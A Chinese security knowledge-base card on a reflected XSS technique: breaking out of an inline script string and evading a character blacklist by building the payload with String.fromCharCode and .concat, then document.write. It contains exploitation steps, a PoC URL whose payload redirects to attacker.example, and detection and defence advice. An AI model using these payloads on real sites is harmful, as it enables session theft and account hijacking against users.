---
id: web-generic-xss-script-context-fromcharcode-concat-document-write
title: 内联 script 字符串反射 XSS 绕特殊字符黑名单：fromCharCode 单参数 + .concat 链拼成单个字符串，减号表达式经 document.write 写回文档执行
type: scenario
domain: web
path: web/generic/xss
technique: xss-script-string-context-fromcharcode-concat-document-write
tags:
- xss
- filter-bypass
- fromcharcode
- concat
- document-write
- javascript-context
- blacklist
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1465
  verified_at: '2026-12-21T09:17:05+08:00'
  notes: 已对照译文核对：内联 script 字符串反射上下文 var user='server'、'-alert(2)-' 基础验证、黑名单拦 双引号/尖括号/斜杠/反斜杠/逗号 而放行 单引号/圆括号/点号/减号、String.fromCharCode 单参数 + .concat 链接避开逗号与过滤字符、经 document.write 写回文档执行（原文先说明可传 eval 后改用 document.write）及 Js2S.py 转换器输出均一致；原文无受影响版本，affected_versions 留空恰当；dedup 复核 top related 为 JS 上下文通用原理卡等，非同链，判 new 成立；译文作者名与真实域名未入卡
url: /docs/web/generic/xss/web-generic-xss-script-context-fromcharcode-concat-document-write/
draft: false
kb_aliases:
- String.fromCharCode concat 绕过
- 逗号被过滤 XSS
- document.write 写回 payload
- 特殊字符黑名单 XSS
- JS 字符串上下文 fromCharCode
---

## 一句话结论

当输入被反射进内联 `<script>` 的 JS 字符串里（如 `var user = 'server';`），而过滤只拦 `" < > / \ ,`、放行 `' ( ) - .` 与字母时：先用 `'` 闭合字符串并用 `-` 构成减法表达式，调用 `document.write(...)`；参数用 `''.concat(String.fromCharCode(N)).concat('片段')…` 拼成单个字符串（每个 `fromCharCode` 只传一个码点以避开逗号，尖括号/斜杠/引号/空格等特殊字符全部由码点生成），把完整 `<script>…</script>` payload 写回文档执行。

## 原理

- **注入上下文**：URL 中的 `server` 被反射进 `<script>var user = 'server';</SCRIPT>`。HTML 实体在 script 内不生效；输入里的 `'` 可以直接闭合字符串字面量，`'server'-alert(2)-'` 变成合法减法表达式，JS 求值时先执行 `alert(2)`。
- **黑名单约束**：应用过滤 `" < > / \ ,`。直写 `<script>`、双引号、斜杠、逗号和反斜杠都不可行；但单引号、圆括号、点号、减号与普通字母可用。
- **fromCharCode 单参数 + concat 链**：常见的 `String.fromCharCode(60,115,…)` 需要逗号，被拦；改为每次只传一个码点 `String.fromCharCode(60)`，再用字符串的 `.concat()` 方法逐段串接（每次调用只带一个参数，同样不需要逗号）。普通字母保留在 `'...'` 单引号片段里，特殊字符用码点，例如：
  `''.concat(String.fromCharCode(60)).concat('script').concat(String.fromCharCode(62)).concat('document').concat(String.fromCharCode(46)).concat('location')…`
- **document.write 落地**：拼出的表达式是一个普通 JS 字符串，不含任何被过滤字符；`document.write(<该字符串>)` 会让浏览器按 HTML 重新解析，写入的 `<script>…</script>` 即被创建执行（等价于用 `eval`，但 `document.write` 更直接可控）。
- **为什么成立**：过滤在「字符串字面层」做，最终执行在「HTML/JS 解析层」；`fromCharCode`/`concat` 在运行时还原被拦字符，两层理解不一致。原文用 Python 脚本 Js2S.py 自动把任意 payload 转成该表达式形式。

## 触发条件

- 用户输入被反射/存储进内联 `<script>` 的字符串字面量中且未做 JS 转义（`var x = 'INPUT';`）。
- 过滤为字符黑名单，拦截 `" < > / \ ,` 但未拦 `' ( ) - .`、字母与 `String.fromCharCode`/`concat`/`document.write` 等函数名。
- 页面允许内联脚本执行（CSP 未禁 inline；若 CSP 存在但允许 inline，document.write 写入的 script 仍可执行）。

## 利用步骤

1. 确认反射上下文与语法：请求 `<script>var user = 'server';` 页面，输入 `'-alert(2)-'` 能弹窗即证明字符串可由 `'` 闭合、`-` 构成表达式。
2. 探测过滤字符：确认 `" < > / \ ,` 被拦（原文实测），`' ( ) - .` 放行。
3. 准备完整 payload（例如 XHR 窃取会话的 `<script>…</script>`），保存为文本文件。
4. 用 Js2S.py（或手工）转换：扫描每个字符——安全字母保留在 `'…'` 片段内；特殊字符（空格、`<`、`>`、`/`、`"`、`.`、`(`、`)`、`=`、`;` 等）各自变成 `String.fromCharCode(N)`，每段用 `.concat(...)` 串接成一个单字符串表达式。
5. 拼成最终 URL：`.../server'-document.write(<表达式>)-'`（`'` 先闭合原字符串，前后 `-` 构成减法表达式）。
6. 访问 URL：document.write 把 payload 写入文档，`<script>` 创建并执行。

## PoC

```text
# 反射上下文
<script>
var user = 'server';
</SCRIPT>

# 第 1 步：基础验证（- 作为减法运算符）
https://<target>/account/settings/server'-alert(2)-'

# 第 2 步：黑名单下最终形态（示意，节选表达式）
https://<target>/Account/Settings/server'-document.write(
  ''.concat(String.fromCharCode(60)).concat('script').concat(String.fromCharCode(62))
     .concat('document').concat(String.fromCharCode(46)).concat('location')
     .concat(String.fromCharCode(46)).concat('replace')
     .concat(String.fromCharCode(40)).concat(String.fromCharCode(34))
     .concat(String.fromCharCode(47)).concat(String.fromCharCode(47))
     .concat('attacker').concat(String.fromCharCode(46)).concat('example')
     .concat(String.fromCharCode(34)).concat(String.fromCharCode(41))
     .concat(String.fromCharCode(59))
     .concat(String.fromCharCode(60)).concat(String.fromCharCode(47))
     .concat('script').concat(String.fromCharCode(62))
) -'
```

```javascript
// 生成器等价逻辑（原文提供 Js2S.py：python Js2S.py payload.txt）
// 逐字符转换：safe 字符并入 '...' 片段；其余字符 -> String.fromCharCode(N)
// 片段之间用 .concat() 连接，整体以 '' 起头，结果为一个无被禁字符的字符串表达式
```

## 变体与关联

- 关联：[[web-generic-xss-javascript-context-injection]]（JS 字符串/表达式/模板字符串上下文的通用原理，含 `'-alert(1)-'` 表达式）。
- 关联：[[web-generic-xss-operator-expression-injection]]（`'-'`、`'+'`、`'*'` 等运算符载荷在双输出点与符号黑名单下的构造）。
- 关联：[[web-generic-xss-encoding-bypass-entity-unicode-hex-octal-base64]]（`String.fromCharCode` 等编码绕过通类）。
- 变体：`document.write` 可换 `eval`；`.concat()` 链可换 `+` 拼接（若 `+` 未过滤）；字符串源也可用 `atob`/`btoa`、正则字面量、模板字符串等构造（见 [[web-generic-xss-regex-literal-string-bypass-btoa-concat]]、[[web-generic-xss-tagged-template-blacklist-bypass]]）。
- 边界：若过滤同时拦 `'`、`(`、`)`、`.`、`-` 或 `fromCharCode`/`concat`/`document.write` 函数名则失效；原文只演示了字母与 `'()-.'` 可用、`"<>\ ,` 被拦的组合。

## 检测与防御

- 检测：请求 URL/参数中出现 `String.fromCharCode(`、`.concat(`、`document.write(`、`'-` 组合；单引号闭合后紧跟减号与函数调用的模式；超长 URL 中大量 `fromCharCode`。
- 防御：不要用字符黑名单做 XSS 防护；对进入 script 的数据做上下文安全的 JS 编码（`JSON.stringify`/`json_encode` 并处理 `</script>`），或把数据放到 `data-*`/`<script type="application/json">`；CSP 用 nonce/hash 限制内联脚本。
- 检测补充：WAF 对 `fromCharCode`、`concat`、`document.write` 等运行时构造与写入函数名做拦截/告警。
